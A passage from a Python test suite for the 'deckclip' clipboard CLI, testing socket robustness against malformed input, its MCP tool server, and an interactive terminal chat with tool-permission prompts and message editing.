        for nonsense in (b"GET / HTTP/1.1\r\n\r\n", b"\xde\xcc\xff\xff\xff\xff", b"\xde\xcc\x00\x00\x00\x02{}"):
            with socket.socket(socket.AF_UNIX) as raw:
                raw.settimeout(10)
                raw.connect(str(DECK.files / "deckclip.sock"))
                raw.sendall(nonsense)
                # It may say why before it hangs up.
                reply = b"".join(iter(lambda: raw.recv(1024), b""))
                self.assertTrue(len(reply) < 200 and b"nonce" not in reply, reply)
        self.assertIn("Connected", deckclip("health"))


class MCP(unittest.TestCase):
    def test_tools_reach_deck(self):
        server = subprocess.Popen(
            [os.environ["DECKCLIP"], "mcp", "serve"], stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
            text=True, env=DECK.environment)

        def call(number, method, params):
            server.stdin.write(json.dumps({"jsonrpc": "2.0", "id": number, "method": method, "params": params}) + "\n")
            server.stdin.flush()
            return json.loads(server.stdout.readline())["result"]

        def tool(number, name, **arguments):
            return call(number, "tools/call", {"name": name, "arguments": arguments})["structuredContent"]

        try:
            client = {"name": "test", "version": "1"}
            call(1, "initialize", {"protocolVersion": "2025-11-25", "capabilities": {}, "clientInfo": client})
            server.stdin.write('{"jsonrpc":"2.0","method":"notifications/initialized"}\n')
            self.assertIn("Invoice", tool(2, "deck_read_clipboard_item", item_id=1)["text"])
            found = tool(3, "deck_search_clipboard_items", query="/app:Xcode")["data"]
            self.assertEqual(found["items"][0]["app_name"], "Xcode")
            self.assertEqual(tool(4, "deck_transform_clipboard_text", prompt="Shout", text="hi")["text"][:16], "You said: Shout\n")
        finally:
            server.stdin.close()
            self.assertEqual(server.wait(10), 0)
            server.stdout.close()


class Terminal:
    """deckclip in a pseudo terminal, and the text it has written there."""

    ESCAPES = re.compile(rb"\x1b\][^\x07\x1b]*(?:\x07|\x1b\\)|\x1b\[[0-?]*[ -/]*[@-~]|\x1b[=>]")

    def __init__(self, *arguments):
        self.process, self.terminal = pty.fork()
        if self.process == 0:
            os.execve(os.environ["DECKCLIP"], ["deckclip", *arguments], DECK.environment)
        self.output = b""

    def wait_for(self, text, seconds=20):
        until = time.monotonic() + seconds
        while text not in self.text:
            if time.monotonic() > until or not self.read(0.2):
                raise AssertionError(f"no {text!r} in:\n{self.text[-3000:]}")
        self.output = b""

    def wait_until(self, is_done, seconds=20):
        """Reads what deckclip draws until `is_done()`. While what it drew is not read, deckclip stops and
        sends nothing to Deck."""
        until = time.monotonic() + seconds
        while not is_done():
            if time.monotonic() > until:
                raise AssertionError("it did not happen, deckclip shows:\n" + self.text[-3000:])
            self.read(0.1)

    def read(self, seconds):
        if select.select([self.terminal], [], [], seconds)[0]:
            try:
                data = os.read(self.terminal, 65536)
            except OSError:
                return False
            # As terminals do when they are asked for their colours and kind.
            if b"\x1b[c" in data:
                os.write(self.terminal, b"\x1b]11;rgb:1e1e/1e1e/1e1e\x1b\\\x1b[?62c")
            self.output += data
        return True

    @property
    def text(self):
        return self.ESCAPES.sub(b"", self.output).decode(errors="replace")

    def type(self, keys):
        os.write(self.terminal, keys.encode())

    def end(self):
        until = time.monotonic() + 10
        while time.monotonic() < until:
            ended, status = os.waitpid(self.process, os.WNOHANG)
            if ended:
                os.close(self.terminal)
                return os.waitstatus_to_exitcode(status)
            self.read(0.1)
        os.kill(self.process, signal.SIGKILL)
        raise AssertionError("deckclip did not end:\n" + self.text[-3000:])


class Chatting(unittest.TestCase):
    def test_a_chat(self):
        chat = Terminal()
        chat.wait_for("Ask anything")
        chat.type("hello from the terminal\r")
        chat.wait_for("You said: hello from the terminal")
        chat.type("search invoice\r")
        chat.wait_for("clips.")
        deckclip("write", "--raw", "delete me from the terminal")
        clip = deckclip("list", "-n", "1", "--json")["items"][0]["item_id"]
        chat.type(f"delete {clip}\r")
        chat.wait_for("Always allow")
        chat.type("3")
        chat.wait_for("Feedback (optional)")
        chat.type("rename it\r")
        chat.wait_for("Go on as they")
        deckclip("get", clip)
        chat.type(f"delete {clip}\r")
        chat.wait_for("Always allow")
        chat.type("1")
        chat.wait_for("The tool said")
        deckclip("get", clip, code=1)
        chat.type("slowly\r")
        chat.wait_for("word9")
        chat.type("\x1b")
        chat.wait_for("Stopped")
        # Before there is an answer the message comes back to be changed.
        chat.type("think 5\r")
        # Once it is saved: Deck may still be starting the answer.
        chat.wait_until(lambda: deckclip("chats", "show", "--json")["messages"][-1]["text"] == "think 5")
        chat.type("\x1b")
        chat.wait_for("Edit message")
        chat.type("\x1b")
        time.sleep(0.3)
        # The message before that is written again, and what came after it is gone.
        chat.type("hello again\r")
        chat.wait_for("You said: hello again")
        time.sleep(0.5)
        chat.type("\x1b")
        chat.wait_for("edit a message")
        chat.type("\x1b")
        chat.wait_for("enter edit")
        chat.type("\r")
        chat.wait_for("Edit message")
        chat.type(" and better\r")
        chat.wait_for("You said: hello again and better")
        chat.type("/retry\r")
        time.sleep(1)
        deckclip("chats", "wait")
        saved = deckclip("chats", "show", "--json")["messages"]
        asked = [message["text"] for message in saved if message["role"] == "user"]
        self.assertEqual(asked[-3:], ["slowly", "think 5", "hello again and better"])
        self.assertEqual(saved[-1]["text"], "You said: hello again and better")
        # What a tool found is there to be opened.
        chat.type("\x0f\x1b[1;5H")
        chat.wait_for("Agreed to ship")
        chat.type("\x10")
        chat.wait_for("All actions")
        chat.type("usage")
        chat.wait_for("Show subscription usage")
        chat.type("\x1b")
        time.sleep(0.3)
        # A change made elsewhere shows here by itself.
        deckclip("model", "stand-in-large")
        chat.wait_for("stand-in-large")
        deckclip("model", "stand-in")
        chat.type("\x04")
        chat.wait_for("deckclip -r ")
        self.assertEqual(chat.end(), 0)

    def test_picking_a_clip(self):
        picking = Terminal("pick")
        picking.wait_for("Invoice B42")
        picking.type("deploy")
        picking.wait_for("Terminal")
        time.sleep(0.5)
        picking.type("\r")
        picking.wait_for("ssh deploy@203.0.113.7 -p 2222")
        self.assertEqual(picking.end(), 0)


if __name__ == "__main__":
    unittest.main(verbosity=2)
